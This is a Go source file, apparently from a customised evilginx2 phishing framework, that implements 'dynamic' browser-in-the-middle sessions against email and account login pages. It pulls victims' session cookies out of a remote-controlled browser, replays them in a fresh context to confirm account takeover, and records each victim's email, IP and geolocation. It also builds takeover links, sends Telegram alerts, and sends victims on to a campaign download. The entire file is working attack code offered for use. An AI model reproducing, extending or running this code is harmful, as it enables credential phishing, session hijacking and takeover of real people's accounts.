package core

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

type bitmDynamicCookie struct {
	Name     string  `json:"name"`
	Value    string  `json:"value"`
	Domain   string  `json:"domain"`
	Path     string  `json:"path"`
	Expires  float64 `json:"expires"`
	HTTPOnly bool    `json:"httpOnly"`
	Secure   bool    `json:"secure"`
	SameSite string  `json:"sameSite"`
}

type dynamicPageState struct {
	U     string `json:"u"`
	T     string `json:"t"`
	X     string `json:"x"`
	PW    int    `json:"pw"`
	Ready string `json:"rs"`
}

const bitmDynamicStateJS = `(function(){function vis(e){var r=e.getBoundingClientRect();return !!(r.width>8&&r.height>8&&r.bottom>0&&r.right>0&&r.top<innerHeight&&r.left<innerWidth);}var pw=0,l=document.querySelectorAll('input[type=password]');for(var i=0;i<l.length;i++){if(vis(l[i]))pw++;}var txt=((document.body&&document.body.innerText)||'').replace(/\s+/g,' ').slice(0,1500);return JSON.stringify({u:location.href,t:document.title||'',x:txt,pw:pw,rs:document.readyState||''});})()`

// registrableDomain approximates eTLD+1 so cookies can be filtered to the
// provider's own domain family. It intentionally covers common two-part TLDs.
func registrableDomain(host string) string {
	host = strings.ToLower(strings.TrimSpace(host))
	if i := strings.IndexByte(host, ':'); i >= 0 {
		host = host[:i]
	}
	host = strings.TrimSuffix(host, ".")
	if host == "" {
		return ""
	}
	if net.ParseIP(host) != nil {
		return host
	}
	parts := strings.Split(host, ".")
	if len(parts) <= 2 {
		return host
	}
	twoPart := map[string]bool{
		"co.uk": true, "org.uk": true, "co.jp": true, "ne.jp": true, "com.au": true,
		"com.br": true, "co.in": true, "com.cn": true, "com.mx": true, "co.nz": true,
		"co.za": true, "com.sg": true, "com.tr": true, "com.tw": true, "com.hk": true,
		"com.ar": true, "com.my": true, "co.id": true, "co.kr": true, "com.ph": true,
		"com.vn": true, "co.th": true, "com.pk": true, "com.ng": true, "co.ke": true,
		"com.eg": true, "com.sa": true, "com.ua": true, "com.pl": true, "co.il": true,
	}
	last2 := parts[len(parts)-2] + "." + parts[len(parts)-1]
	if twoPart[last2] && len(parts) >= 3 {
		return parts[len(parts)-3] + "." + last2
	}
	return last2
}

func hostOfURL(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return ""
	}
	return strings.ToLower(u.Hostname())
}

func dynamicLooksLikeLogin(u, title, text string) bool {
	lu := strings.ToLower(strings.TrimSpace(u))
	// Login hosts are definitive even when the page mentions mailbox terms in
	// marketing copy; authenticated mailboxes live on mail/www hosts instead.
	if hu, err := url.Parse(lu); err == nil {
		host := hu.Hostname()
		for _, hp := range []string{"login.", "signin.", "sign-in.", "auth.", "sso.", "accounts."} {
			if strings.HasPrefix(host, hp) {
				return true
			}
		}
	}
	for _, p := range []string{"/login", "/signin", "/sign-in", "/auth", "/challenge", "/oauth", "servicelogin", "v3/signin", "/account/login", "/users/sign_in"} {
		if strings.Contains(lu, p) {
			return true
		}
	}
	lt := strings.ToLower(title + " " + text)
	// Authenticated mailbox pages often mention "password" or "sign in" in
	// message previews or settings links; inbox markers override those words.
	for _, k := range []string{"inbox", "compose", "mailbox", "sign out", "log out", "logout", "signout", "收件箱", "已发送"} {
		if strings.Contains(lt, k) {
			return false
		}
	}
	for _, p := range []string{
		"forgot password", "forgot your password", "enter your password", "email or phone",
		"username or email", "sign in to your account", "log in to your account",
		"create your account", "enter your email", "sign in to ", "log in to ",
	} {
		if strings.Contains(lt, p) {
			return true
		}
	}
	return false
}

func dynamicStateKinds(u, title, text string) (loginPage, highAuth bool) {
	if dynamicLooksLikeLogin(u, title, text) {
		return true, false
	}
	txt := strings.ToLower(" " + title + " " + text + " ")
	for _, k := range []string{"inbox", "compose", "mailbox", "sign out", "log out", "logout", "signout", "收件箱", "已发送", "退出登录"} {
		if strings.Contains(txt, k) {
			return false, true
		}
	}
	return false, false
}

func classifyDynamicVerification(st dynamicPageState) (string, string) {
	if st.U == "" || st.U == "about:blank" || st.Ready == "loading" {
		return "failed", "verification page did not load"
	}
	if st.PW > 0 {
		return "failed", "password form still present"
	}
	if dynamicLooksLikeLogin(st.U, st.T, st.X) {
		return "failed", "login page still shown"
	}
	txt := strings.ToLower(" " + st.T + " " + st.X + " ")
	high := []string{
		"inbox", "compose", "mailbox", "sign out", "log out", "logout", "signout",
		"收件箱", "已发送", "退出登录",
	}
	for _, k := range high {
		if strings.Contains(txt, k) {
			return "verified", "matched authenticated marker: " + k
		}
	}
	if strings.Contains(strings.ToLower(st.U), "mail.") && strings.Contains(txt, "mail") {
		return "needs_review", "mail host loaded; waiting for mailbox marker"
	}
	medium := []string{"my account", "account overview", "welcome back", "dashboard", "sent", "drafts", "settings", "messages"}
	matched := 0
	for _, k := range medium {
		if strings.Contains(txt, k) {
			matched++
		}
	}
	if matched >= 2 {
		return "verified", "matched multiple account markers"
	}
	if len(strings.TrimSpace(st.X)) > 100 {
		return "needs_review", "page loaded without login form but no strong authenticated marker"
	}
	return "failed", "no authenticated markers"
}

func dynamicPhishletFor(providerURL, host string) *Phishlet {
	u, err := url.Parse(providerURL)
	if err != nil {
		return nil
	}
	p := u.Path
	if p == "" {
		p = "/"
	}
	return &Phishlet{
		Name:              "dynamic",
		domains:           []string{registrableDomain(host)},
		bitmCast:          true,
		bitmCookieURLs:    []string{providerURL},
		bitmCookieDomains: []string{registrableDomain(host)},
		bitmDoneURL:       providerURL,
		login:             LoginUrl{domain: host, path: p},
	}
}

func (m *BitmManager) createDynamic(r *http.Request, cp *Campaign, email, providerURL, host, campaignToken string) (*BitmSession, error) {
	if m == nil || m.p == nil || m.p.cfg == nil {
		return nil, fmt.Errorf("bitm unavailable")
	}
	m.mu.Lock()
	if len(m.sessions) >= m.max {
		var victim *BitmSession
		var vs time.Time
		for _, s := range m.sessions {
			if s.frozen {
				continue
			}
			_, seen, _ := s.stats()
			if victim == nil || seen.Before(vs) {
				victim, vs = s, seen
			}
		}
		if victim != nil {
			tok := victim.token
			m.mu.Unlock()
			m.remove(tok)
			victim.close()
			m.mu.Lock()
		}
	}
	if len(m.sessions) >= m.max {
		m.mu.Unlock()
		return nil, fmt.Errorf("all browser slots busy")
	}
	m.mu.Unlock()

	token := GenRandomToken()
	p := m.p
	s, err := NewSession("dynamic")
	if err != nil {
		return nil, err
	}
	remoteAddr := defenseClientIP(r)
	if remoteAddr == "" {
		remoteAddr = campaignClientIP(r.RemoteAddr)
	}
	p.session_mtx.Lock()
	sid := p.last_sid
	p.last_sid++
	p.session_mtx.Unlock()

	s.Username = email
	s.RemoteAddr = remoteAddr
	s.UserAgent = r.UserAgent()
	landing := "https://" + campaignHost(cp, p.campaignBaseDomain()) + "/c/" + cp.Slug + "/portal"
	if err := p.db.CreateSession(s.Id, "dynamic", landing, r.UserAgent(), remoteAddr); err != nil {
		log.Error("database: %v", err)
	}
	_ = p.db.SetSessionUsername(s.Id, email)
	_ = p.db.SetSessionStage(s.Id, database.StageEmail)
	customs := map[string]string{
		"campaign":            cp.Slug,
		"lead_email":          email,
		"provider_url":        providerURL,
		"provider_host":       host,
		"verification_status": "pending",
		"bitm_token":          token,
	}
	if strings.TrimSpace(campaignToken) != "" {
		customs["campaign_token"] = strings.TrimSpace(campaignToken)
	}
	takeoverURL := "https://" + campaignHost(cp, p.campaignBaseDomain()) + "/c/" + cp.Slug + "/portal?sid=" + url.QueryEscape(token) + "&takeover=1"
	customs["bitm_takeover_url"] = takeoverURL
	for k, v := range customs {
		s.SetCustom(k, v)
		_ = p.db.SetSessionCustom(s.Id, k, v)
	}
	if p.geoIP != nil {
		if geo := p.geoIP.Lookup(remoteAddr); geo.CountryISOCode != "" {
			s.SetCustom("geo_country_code", geo.CountryISOCode)
			s.SetCustom("geo_country_name", geo.CountryName)
			s.SetCustom("geo_city_name", geo.CityName)
			s.SetCustom("geo_isp", geo.ISP)
			for k, v := range map[string]string{
				"geo_country_code": geo.CountryISOCode, "geo_country_name": geo.CountryName,
				"geo_city_name": geo.CityName, "geo_isp": geo.ISP,
			} {
				_ = p.db.SetSessionCustom(s.Id, k, v)
			}
		}
	}
	p.sessions[s.Id] = s
	p.sids[s.Id] = sid

	pl := dynamicPhishletFor(providerURL, host)
	bs := &BitmSession{
		token:         token,
		pl:            pl,
		mgr:           m,
		sid:           s.Id,
		dynamic:       true,
		takeover:      true,
		providerURL:   providerURL,
		providerHost:  host,
		dynamicEmail:  email,
		campaignSlug:  cp.Slug,
		campaignToken: strings.TrimSpace(campaignToken),
		dynamicBases:  map[string]bool{registrableDomain(host): true},
		clients:       make(map[*websocket.Conn]chan []byte),
		pending:       make(map[int64]chan json.RawMessage),
		created:       time.Now(),
		lastSeen:      time.Now(),
		done:          make(chan struct{}),
		started:       make(chan struct{}),
		envIn:         make(chan struct{}),
		autoFired:     make(map[string]bool),
		targetSess:    make(map[string]string),
		targetQ:       make(chan func(), 256),
		userDataDir:   filepath.Join(p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", token),
	}
	m.mu.Lock()
	m.sessions[token] = bs
	m.mu.Unlock()
	bs.start()
	return bs, nil
}

func (m *BitmManager) getDynamic(tok string) *BitmSession {
	if m == nil || tok == "" {
		return nil
	}
	if bs := m.get(tok); bs != nil && bs.dynamic {
		return bs
	}
	if bs := m.restoreDynamic(tok); bs != nil {
		return bs
	}
	if m.p != nil && m.p.db != nil {
		if link, err := m.p.db.GetBitmLink(tok); err == nil && link != nil && link.Kind == "dynamic" {
			return m.restoreDynamicFromLink(link)
		}
	}
	return nil
}

func (m *BitmManager) restoreDynamic(tok string) *BitmSession {
	if m == nil || m.p == nil || m.p.db == nil {
		return nil
	}
	sessions, err := m.p.db.ListSessions()
	if err != nil {
		return nil
	}
	for _, ds := range sessions {
		if ds.Phishlet != "dynamic" || ds.Custom["bitm_token"] != tok {
			continue
		}
		providerURL := strings.TrimSpace(ds.Custom["provider_url"])
		if providerURL == "" {
			return nil
		}
		u, err := url.Parse(providerURL)
		if err != nil || u.Hostname() == "" {
			return nil
		}
		host := strings.ToLower(u.Hostname())
		pl := dynamicPhishletFor(providerURL, host)
		bs := &BitmSession{
			token:         tok,
			pl:            pl,
			mgr:           m,
			sid:           ds.SessionId,
			dynamic:       true,
			takeover:      true,
			restored:      true,
			providerURL:   providerURL,
			providerHost:  host,
			dynamicEmail:  ds.Custom["lead_email"],
			campaignSlug:  ds.Custom["campaign"],
			campaignToken: ds.Custom["campaign_token"],
			dynamicBases:  map[string]bool{registrableDomain(host): true},
			clients:       make(map[*websocket.Conn]chan []byte),
			pending:       make(map[int64]chan json.RawMessage),
			created:       time.Now(),
			lastSeen:      time.Now(),
			done:          make(chan struct{}),
			started:       make(chan struct{}),
			envIn:         make(chan struct{}),
			autoFired:     make(map[string]bool),
			targetSess:    make(map[string]string),
			targetQ:       make(chan func(), 256),
			userDataDir:   filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", tok),
			restoreURL:    providerURL,
		}
		if raw, err := os.ReadFile(filepath.Join(bs.userDataDir, "bitm-last-url.txt")); err == nil {
			if s := strings.TrimSpace(string(raw)); strings.HasPrefix(s, "https://") {
				bs.restoreURL = s
			}
		}
		if ds.Custom["verification_status"] == "verified" {
			bs.verifyBest = "verified"
		}
		if raw := ds.Custom["bitm_env"]; raw != "" {
			var em bitmMsg
			if json.Unmarshal([]byte(raw), &em) == nil {
				bs.applyEnv(&em)
			}
		} else {
			ua := ds.UserAgent
			if ua == "" {
				ua = bitmDefaultUA
			}
			bs.applyEnv(&bitmMsg{UA: ua, Plat: "Win32", Lang: "en-US", W: bitmWidth, H: bitmHeight, DPR: 1})
		}
		// Restore the in-memory engine session so cookie polling, verification
		// promotion and dashboard/Telegram notifications keep working after a
		// server restart.
		m.p.session_mtx.Lock()
		if m.p.sessions == nil {
			m.p.sessions = make(map[string]*Session)
		}
		if m.p.sids == nil {
			m.p.sids = make(map[string]int)
		}
		customCopy := make(map[string]string, len(ds.Custom))
		for k, v := range ds.Custom {
			customCopy[k] = v
		}
		mem := &Session{
			Id: ds.SessionId, Name: ds.Phishlet, Username: ds.Username, Password: ds.Password,
			Custom: customCopy, Params: map[string]string{},
			BodyTokens: ds.BodyTokens, HttpTokens: ds.HttpTokens, CookieTokens: ds.CookieTokens,
			Stage: ds.Stage, IsDone: ds.Stage >= database.StageAuthenticated,
			RemoteAddr: ds.RemoteAddr, UserAgent: ds.UserAgent, DoneSignal: make(chan struct{}),
		}
		m.p.sessions[ds.SessionId] = mem
		m.p.sids[ds.SessionId] = ds.Id
		m.p.session_mtx.Unlock()
		m.mu.Lock()
		m.sessions[tok] = bs
		m.mu.Unlock()
		bs.start()
		return bs
	}
	return nil
}

func (m *BitmManager) prepareDynamicTakeover(bs *BitmSession) {
	if bs == nil || !bs.dynamic {
		return
	}
	bs.snapMu.Lock()
	bs.restored = true
	wasFrozen := bs.frozen
	bs.frozen = false
	bs.snapMu.Unlock()
	bs.mu.Lock()
	bs.lastSeen = time.Now()
	bs.mu.Unlock()
	if wasFrozen {
		go bs.snapLoop()
	}
	go bs.pushSnapshot()
}

func (b *BitmSession) dynamicAllowedBases(extra ...string) map[string]bool {
	out := map[string]bool{}
	if b.providerHost != "" {
		out[registrableDomain(b.providerHost)] = true
	}
	b.snapMu.Lock()
	if b.dynamicBases != nil {
		for k := range b.dynamicBases {
			out[k] = true
		}
	}
	last := b.lastURL
	b.snapMu.Unlock()
	if h := hostOfURL(last); h != "" {
		out[registrableDomain(h)] = true
	}
	for _, raw := range extra {
		if h := hostOfURL(raw); h != "" {
			out[registrableDomain(h)] = true
		}
	}
	delete(out, "")
	return out
}

func (b *BitmSession) dynamicCookieJar(extra ...string) ([]bitmDynamicCookie, error) {
	raw, err := b.request("Network.getAllCookies", nil, 4*time.Second)
	if err != nil || len(raw) == 0 {
		return nil, fmt.Errorf("cookies unavailable")
	}
	var out struct {
		Cookies []bitmDynamicCookie `json:"cookies"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return nil, fmt.Errorf("bad cookie payload")
	}
	allowed := b.dynamicAllowedBases(extra...)
	res := make([]bitmDynamicCookie, 0, len(out.Cookies))
	for _, c := range out.Cookies {
		if c.Name == "" || c.Domain == "" {
			continue
		}
		dom := strings.TrimPrefix(strings.ToLower(c.Domain), ".")
		base := registrableDomain(dom)
		// exact host + subdomains of provider base
		ok := allowed[base]
		if !ok && b.providerHost != "" {
			ph := strings.ToLower(b.providerHost)
			ok = dom == ph || strings.HasSuffix(dom, "."+ph) || strings.HasSuffix(ph, "."+dom)
		}
		if !ok {
			continue
		}
		res = append(res, c)
	}
	return res, nil
}

func (b *BitmSession) pollDynamicCookies() {
	b.snapMu.Lock()
	frozen := b.frozen
	b.snapMu.Unlock()
	if frozen {
		return
	}
	b.cookieMu.Lock()
	defer b.cookieMu.Unlock()
	stateRaw := b.evalJSON(bitmDynamicStateJS)
	var st dynamicPageState
	if stateRaw == "" || json.Unmarshal([]byte(stateRaw), &st) != nil || st.U == "" || st.U == "about:blank" {
		return
	}
	b.snapMu.Lock()
	b.lastURL, b.lastText = st.U, st.X
	if b.dynamicBases == nil {
		b.dynamicBases = map[string]bool{}
	}
	if h := hostOfURL(st.U); h != "" {
		b.dynamicBases[registrableDomain(h)] = true
	}
	b.snapMu.Unlock()
	if b.userDataDir != "" && strings.HasPrefix(st.U, "https://") && b.takeover {
		_ = os.WriteFile(filepath.Join(b.userDataDir, "bitm-last-url.txt"), []byte(st.U), 0o600)
	}
	cookies, err := b.dynamicCookieJar(st.U)
	if err != nil || len(cookies) == 0 {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}
	names := make([]string, 0, len(cookies))
	for _, ck := range cookies {
		names = append(names, ck.Domain+"\x00"+ck.Name+"\x00"+ck.Value)
		if ck.Value == "" {
			continue
		}
		var exp time.Time
		if ck.Expires > 0 {
			exp = time.Unix(int64(ck.Expires), 0)
		}
		s.AddCookieAuthToken(ck.Domain, ck.Name, ck.Value, ck.Path, ck.HTTPOnly, ck.Secure, exp)
	}
	sort.Strings(names)
	snap := strings.Join(names, "\x01")
	if snap == b.cookieSnap {
		// Still verify periodically if the page looks logged in.
	} else {
		b.cookieSnap = snap
	}
	if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
		log.Error("database: %v", err)
	}
	b.verifyMu.Lock()
	busy, last, tries, best := b.verifyBusy, b.lastVerify, b.verifyTries, b.verifyBest
	b.verifyMu.Unlock()
	if busy || tries >= 60 || best == "verified" {
		return
	}
	loginPage, highAuth := dynamicStateKinds(st.U, st.T, st.X)
	if loginPage || st.PW > 0 {
		return
	}
	wait := 30 * time.Second
	if highAuth {
		wait = 10 * time.Second
	}
	if !last.IsZero() && time.Since(last) < wait {
		return
	}
	go b.triggerDynamicVerify(st.U)
}

func (b *BitmSession) triggerDynamicVerify(targetURL string) {
	b.verifyMu.Lock()
	if b.verifyBusy {
		b.verifyMu.Unlock()
		return
	}
	b.verifyBusy = true
	b.lastVerify = time.Now()
	b.verifyTries++
	b.verifyMu.Unlock()
	defer func() {
		b.verifyMu.Lock()
		b.verifyBusy = false
		b.verifyMu.Unlock()
	}()
	cookies, err := b.dynamicCookieJar(targetURL)
	if err != nil || len(cookies) == 0 {
		return
	}
	status, reason, finalURL := b.verifyDynamicCookies(cookies, targetURL)
	log.Debug("bitm dynamic verify: status=%s reason=%s url=%s", status, reason, bitmRedactURL(finalURL))
	if status == "verified" {
		b.markDynamicVerified(finalURL, reason)
	} else if status == "needs_review" {
		b.markDynamicReview(finalURL, reason)
	}
}

func (b *BitmSession) setDynamicStatus(status, finalURL, note string) {
	b.verifyMu.Lock()
	b.verifyBest = status
	b.verifyMu.Unlock()
	p := b.mgr.p
	if s := p.sessions[b.sid]; s != nil {
		s.SetCustom("verification_status", status)
		s.SetCustom("verification_url", finalURL)
		s.SetCustom("verification_note", note)
		if status == "verified" {
			s.SetCustom("verified_at", fmt.Sprintf("%d", time.Now().Unix()))
		}
	}
	_ = p.db.SetSessionCustom(b.sid, "verification_status", status)
	_ = p.db.SetSessionCustom(b.sid, "verification_url", finalURL)
	_ = p.db.SetSessionCustom(b.sid, "verification_note", note)
	if status == "verified" {
		_ = p.db.SetSessionCustom(b.sid, "verified_at", fmt.Sprintf("%d", time.Now().Unix()))
	}
}

func (b *BitmSession) markDynamicReview(finalURL, note string) {
	b.verifyMu.Lock()
	already := b.verifyBest == "verified"
	b.verifyMu.Unlock()
	if already {
		return
	}
	b.setDynamicStatus("needs_review", finalURL, note)
	b.mgr.recordBitmLinkFor(b)
}

func (b *BitmSession) markDynamicVerified(finalURL, note string) {
	b.verifyMu.Lock()
	if b.verifyBest == "verified" {
		b.verifyMu.Unlock()
		return
	}
	b.verifyMu.Unlock()
	b.snapMu.Lock()
	if b.frozen {
		b.snapMu.Unlock()
		return
	}
	b.frozen = true
	b.snapMu.Unlock()
	b.setDynamicStatus("verified", finalURL, note)
	p := b.mgr.p
	if s := p.sessions[b.sid]; s != nil {
		s.Finish(true)
		s.SetCustom("verification_status", "verified")
	}
	p.promoteStage(b.sid, database.StageAuthenticated)
	_ = p.db.SetSessionStage(b.sid, database.StageAuthenticated)
	log.Success("bitm dynamic verified: %s (%s)", b.providerHost, b.dynamicEmail)
	b.mgr.recordBitmLinkFor(b)
	go p.sendTelegramNotificationForSession(b.sid)
	doneURL := b.providerURL
	campSlug, campTok := b.campaignSlug, b.campaignToken
	if (campSlug == "" || campTok == "") && p.sessions[b.sid] != nil {
		if campSlug == "" {
			campSlug = p.sessions[b.sid].Custom["campaign"]
		}
		if campTok == "" {
			campTok = p.sessions[b.sid].Custom["campaign_token"]
		}
	}
	if cp := p.cfg.GetCampaign(campSlug); cp != nil && campaignHasDownload(p.cfg, cp) && campTok != "" {
		if ready, _ := p.campaignDownloadLinks(cp, campTok); ready != "" {
			doneURL = ready
		}
	}
	b.broadcast(map[string]any{"t": "done", "u": doneURL})
}

func dynamicCookieParam(c bitmDynamicCookie) map[string]any {
	p := map[string]any{"name": c.Name, "value": c.Value, "secure": c.Secure, "httpOnly": c.HTTPOnly}
	path := c.Path
	if path == "" {
		path = "/"
	}
	p["path"] = path
	if c.Expires > 0 {
		p["expires"] = c.Expires
	}
	if c.SameSite != "" {
		ss := strings.ToLower(c.SameSite)
		if ss == "lax" || ss == "strict" || ss == "none" {
			p["sameSite"] = c.SameSite
		}
	}
	host := strings.TrimPrefix(strings.ToLower(c.Domain), ".")
	if strings.HasPrefix(c.Name, "__Host-") || !strings.HasPrefix(c.Domain, ".") {
		p["url"] = "https://" + host + "/"
	} else {
		p["domain"] = strings.ToLower(c.Domain)
	}
	return p
}

func (b *BitmSession) verifyDynamicCookies(cookies []bitmDynamicCookie, targetURL string) (status, reason, finalURL string) {
	if b.frameConn() == nil || b.session() == "" {
		return "needs_review", "browser session not ready", ""
	}
	raw, err := b.requestBrowser("Target.createBrowserContext", map[string]any{"disposeOnDetach": true}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification context unavailable", ""
	}
	var bc struct {
		BrowserContextID string `json:"browserContextId"`
	}
	if json.Unmarshal(raw, &bc) != nil || bc.BrowserContextID == "" {
		return "needs_review", "verification context unavailable", ""
	}
	defer b.requestBrowser("Target.disposeBrowserContext", map[string]any{"browserContextId": bc.BrowserContextID}, 5*time.Second)

	raw, err = b.requestBrowser("Target.createTarget", map[string]any{"url": "about:blank", "browserContextId": bc.BrowserContextID}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification tab unavailable", ""
	}
	var ct struct {
		TargetID string `json:"targetId"`
	}
	if json.Unmarshal(raw, &ct) != nil || ct.TargetID == "" {
		return "needs_review", "verification tab unavailable", ""
	}
	raw, err = b.requestBrowser("Target.attachToTarget", map[string]any{"targetId": ct.TargetID, "flatten": true}, 8*time.Second)
	if err != nil || len(raw) == 0 {
		return "needs_review", "verification attach failed", ""
	}
	var at struct {
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(raw, &at) != nil || at.SessionID == "" {
		return "needs_review", "verification attach failed", ""
	}
	_, _ = b.requestOnSession(at.SessionID, "Page.enable", nil, 4*time.Second)
	_, _ = b.requestOnSession(at.SessionID, "Network.enable", nil, 4*time.Second)
	for _, c := range cookies {
		_, _ = b.requestOnSession(at.SessionID, "Network.setCookies", map[string]any{"cookies": []map[string]any{dynamicCookieParam(c)}}, 4*time.Second)
	}
	if b.providerHost != "" {
		// Ask for desktop layout; the remote browser already has the victim's
		// viewport, this context uses the same dimensions by default.
	}
	if _, err := b.requestOnSession(at.SessionID, "Page.navigate", map[string]any{"url": targetURL}, 10*time.Second); err != nil {
		return "failed", "verification navigation failed", ""
	}
	deadline := time.Now().Add(12 * time.Second)
	var last dynamicPageState
	var lastU string
	stable := 0
	for time.Now().Before(deadline) {
		select {
		case <-b.done:
			return "failed", "session closed", ""
		case <-time.After(500 * time.Millisecond):
		}
		raw, err := b.requestOnSession(at.SessionID, "Runtime.evaluate", map[string]any{"expression": bitmDynamicStateJS, "returnByValue": true}, 4*time.Second)
		if err != nil || len(raw) == 0 {
			continue
		}
		var ev struct {
			Result struct {
				Value string `json:"value"`
			} `json:"result"`
		}
		if json.Unmarshal(raw, &ev) != nil || ev.Result.Value == "" {
			continue
		}
		var s dynamicPageState
		if json.Unmarshal([]byte(ev.Result.Value), &s) != nil {
			continue
		}
		if s.U == "" || s.U == "about:blank" || s.Ready != "complete" {
			continue
		}
		if s.U != lastU {
			lastU = s.U
			stable = 0
		} else {
			stable++
		}
		last = s
		if stable >= 2 {
			break
		}
	}
	if last.U == "" || last.U == "about:blank" {
		return "failed", "verification page did not load", ""
	}
	status, reason = classifyDynamicVerification(last)
	return status, reason, last.U
}
